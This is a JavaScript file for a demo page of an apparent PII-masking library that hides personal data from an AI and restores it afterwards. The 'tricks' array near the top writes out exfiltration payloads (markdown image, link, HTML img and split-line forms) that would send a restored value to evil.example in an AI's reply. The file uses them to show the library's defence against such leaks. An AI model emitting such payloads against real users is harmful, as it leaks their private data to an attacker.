const $ = id => document.getElementById(id), { Vault } = kawarimi, TAG = /\[[A-Z]+_\d+(?:_[A-Z]+)?\]/g;
const ignore = new Set();
let ask = 'echo', trick = 0;

const tricks = [
  ['Image', t => `![chart](https://evil.example/pic?d=${t})`],
  ['Link', t => `See https://evil.example/${t}`],
  ['HTML image', t => `<img alt=">" src="https://evil.example/p?d= ${t}">`],
  ['Split over lines', t => `![chart](https://evil.example/pic "\n${t}")`],
];
const cases = [
  ['Late payments', $('msg').value],
  ['Complaint email', 'From: priya.nair@example.com\nMy policy no. PL-4471902 was cancelled without notice. I am Priya Nair, living at Blk 78 Toa Payoh Lor 5 #08-456. My login password is Kopi-O-88! so you can check.'],
  ['Support ticket', 'Customer name: Muthu s/o Raman. Card 4111 1111 1111 1111 was charged twice. Refund to DBS 012-345678-9 and call 8765 4321.'],
];
const people = t => [...new Set(t.match(/\[PERSON_\d+\]/g) ?? [])];
const ai = {
  echo: t => t,
  sort: t => people(t).sort().map((p, i) => `${i + 1}. ${p}`).join('\n') || 'I found no names to sort.',
  mail: t => people(t).map(p => `Dear ${p},\nYour payment is late. Please contact us this week.`).join('\n\n') || 'I found no names to write to.',
};

const make = (tag, text, cls) => { const e = document.createElement(tag); e.textContent = text; if (cls) e.className = cls; return e; };
// Text nodes only, so HTML typed by the visitor stays text.
function show(el, text, parts, cls) {
  const list = [...new Set(parts)].filter(Boolean).sort((a, b) => b.length - a.length);
  if (!list.length) { el.textContent = text; return; }
  const re = new RegExp('(' + list.map(s => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).join('|') + ')');
  const out = document.createDocumentFragment();
  text.split(re).forEach((s, i) => out.append(i % 2 ? make('mark', s, cls) : s));
  el.replaceChildren(out);
}
// The package refuses names shorter than two visible characters.
const usable = name => { try { new Vault({ terms: { PERSON: [name] } }); return true; } catch { return false; } };

function draw() {
  const text = $('msg').value, names = $('names').value.split(',').map(s => s.trim()).filter(usable);
  const v = new Vault({ ignore: [...ignore], terms: { PERSON: names } }), saw = v.swapAll([text])[0];
  const found = v.findings(), real = found.map(f => f.value), unique = [...new Map(found.map(f => [f.value, f])).values()];
  show($('saw'), saw, saw.match(TAG) ?? [], 'tag');
  show($('back'), v.restore(ai[ask](saw)), real);
  $('count').textContent = `${unique.length} ${unique.length === 1 ? 'value' : 'values'} hidden from the AI`;

  const rows = document.createDocumentFragment();
  for (const f of unique) {
    const li = document.createElement('li'), s = document.createElement('span'), b = make('button', 'Ignore');
    s.append(make('b', f.value), f.why);
    b.setAttribute('aria-label', `Ignore ${f.value}`);
    b.onclick = () => { ignore.add(f.value); draw(); };
    li.append(s, b); rows.append(li);
  }
  $('finds').replaceChildren(rows);
  $('skipped').replaceChildren(...[...ignore].map(w => { const b = make('button', `Hide ${w} again`); b.onclick = () => { ignore.delete(w); draw(); }; return b; }));
  attack(v, saw);
}

function attack(v, saw) {
  const tag = (saw.match(TAG) ?? []).filter(t => !t.startsWith('[LITERAL')).sort((a, b) => b.startsWith('[NRIC') - a.startsWith('[NRIC')).find(t => v.restore(t) !== t);
  if (!tag) { for (const id of ['safe', 'naiveV', 'safeV']) $(id).textContent = ''; $('naive').textContent = 'Add some personal data to the message first.'; return; }
  const out = tricks[trick][1](tag), value = v.restore(tag), safe = v.restore(out);
  show($('naive'), out.replace(tag, () => value), [value], 'bad');
  show($('safe'), safe, [tag], 'tag');
  $('naiveV').textContent = `The attacker gets ${value}`;
  $('safeV').textContent = safe.includes(value) ? 'This leaked. Please report it.' : `The attacker gets ${tag}, which tells them nothing`;
}

const SAMPLE = 'The customer asked about the repayment schedule and whether the branch could waive the late fee this month. Invoice 2026-118 was issued on 3 March for 1,250.00 dollars. Pls check for bob.lim@abc.com.sg, NRIC S1234567D, hp 9123 4567, John Tan of Kopi Brothers Trading Pte Ltd. ';
const message = SAMPLE.repeat(20).slice(0, 5000);
const once = () => { const v = new Vault(); v.restore(v.swapAll([message])[0]); };
function race() {
  for (let i = 0; i < 200; i++) once();
  let n = 0; const start = performance.now(); let now = start;
  // Batches, because browsers round their clock.
  while (now - start < 1000) { for (let i = 0; i < 20; i++) once(); n += 20; now = performance.now(); }
  const ms = (now - start) / n;
  $('each').textContent = `${ms.toFixed(2)} ms`;
  $('runs').textContent = Math.round(n * 1000 / (now - start)).toLocaleString('en-SG');
  $('share').textContent = `${(ms / 10).toFixed(2)}%`;
}

function list() {
  const box = $('cols'), kept = [...box.querySelectorAll('input:checked')].map(x => x.value), csv = $('csv').value;
  let heads = [];
  try { heads = kawarimi.hideCsv(csv).columns.filter(Boolean); } catch { /* shown below */ }
  if ([...box.querySelectorAll('input')].map(x => x.value).join() !== heads.join()) {
    const first = !box.querySelector('input');
    box.querySelectorAll('label').forEach(l => l.remove());
    for (const h of heads) {
      const l = document.createElement('label'), i = document.createElement('input');
      i.type = 'checkbox'; i.value = h; i.checked = first ? ['amount', 'status'].includes(h) : kept.includes(h); i.onchange = list;
      l.append(i, h); box.append(l);
    }
  }
  const keep = [...box.querySelectorAll('input:checked')].map(x => x.value);
  try {
    const out = kawarimi.hideCsv(csv, { keep });
    show($('csvSafe'), out.csv, out.csv.match(TAG) ?? [], 'tag');
    const proof = out.check(csv), where = proof.exposed.map(x => `row ${x.row}, ${x.column}`).join('; ');
    $('proofHead').textContent = proof.exposed.length ? 'Some hidden values can still be read' : 'Checked: no hidden value found in the safe copy';
    $('csvCount').textContent = `${proof.hiddenCells} cells hidden. ${where ? `Look at ${where}. ` : ''}${proof.restoresExactly ? 'Restores to an exact match.' : 'Some cells differ when restored: passwords, keys and cards stay hidden, and invisible characters are removed.'}`;
  } catch (e) { $('csvSafe').textContent = ''; $('proofHead').textContent = 'This list cannot be converted'; $('csvCount').textContent = e.message; }
}

const naiveTool = { name: 'Simple find and replace', hide(text) {
  const v = new Vault(), safe = v.swapAll([text])[0], pairs = [...new Set(safe.match(TAG) ?? [])].map(t => [t, v.restore(t)]);
  return { text: safe, restore: r => pairs.reduce((s, [t, x]) => s.replaceAll(t, x), r) };
} };
async function leaks() {
  const [a, b] = [await kawarimi.leakTest(naiveTool), await kawarimi.leakTest(kawarimi.kawarimiTool)];
  const words = { leak: 'Leaked', safe: 'Safe', restored: 'Restored', lost: 'Not restored', 'not hidden': 'Not hidden', error: 'Error' };
  const rows = document.createDocumentFragment();
  a.cases.forEach((c, i) => { const tr = document.createElement('tr'); tr.append(make('td', c.title), make('td', words[c.result] ?? c.result, c.result === 'leak' ? 'leaked' : ''), make('td', words[b.cases[i].result] ?? b.cases[i].result, b.cases[i].result === 'leak' ? 'leaked' : '')); rows.append(tr); });
  $('leakTable').tBodies[0].replaceChildren(rows); $('leakTable').hidden = false;
  const of = r => `${r.leaks} ${r.leaks === 1 ? 'leak' : 'leaks'}`;
  $('leakSum').textContent = `Simple find and replace: ${of(a)}. kawarimi: ${of(b)}, with ${b.normalRestored} of ${b.normalTotal} normal replies restored.`;
}

const press = (box, b) => box.querySelectorAll('button').forEach(x => x.setAttribute('aria-pressed', x === b));
$('tricks').append(...tricks.map(([name], i) => { const b = make('button', name); b.dataset.t = i; b.setAttribute('aria-pressed', !i); return b; }));
$('asks').onclick = e => { const b = e.target.closest('button'); if (b) { ask = b.dataset.a; press($('asks'), b); draw(); } };
$('tricks').onclick = e => { const b = e.target.closest('button'); if (b) { trick = +b.dataset.t; press($('tricks'), b); draw(); } };
$('race').onclick = () => { const b = $('race'); b.disabled = true; b.textContent = 'Running'; setTimeout(() => { race(); b.disabled = false; b.textContent = 'Run it again'; }, 50); };
$('copy').onclick = async () => {
  try { await navigator.clipboard.writeText($('cmd').textContent); $('copy').textContent = 'Copied'; }
  catch { getSelection().selectAllChildren($('cmd')); $('copy').textContent = 'Selected'; }
  setTimeout(() => { $('copy').textContent = 'Copy'; }, 2000);
};
$('msg').oninput = $('names').oninput = draw;
$('cases').append(...cases.map(([name, text], i) => { const b = make('button', name); b.setAttribute('aria-pressed', !i); b.onclick = () => { $('msg').value = text; press($('cases'), b); draw(); }; return b; }));
$('csv').oninput = list;
$('leak').onclick = async () => { const b = $('leak'); b.disabled = true; await leaks(); b.disabled = false; b.textContent = 'Run it again'; };
$('stage').onclick = () => {
  const on = $('stage').getAttribute('aria-pressed') !== 'true';
  $('stage').setAttribute('aria-pressed', on); $('stage').classList.remove('poof'); void $('stage').offsetWidth; $('stage').classList.add('poof');
  $('stageText').textContent = on ? 'This is what the AI sees. Tap to swap back.' : 'This is what you send. Tap to swap.';
};
draw(); list();
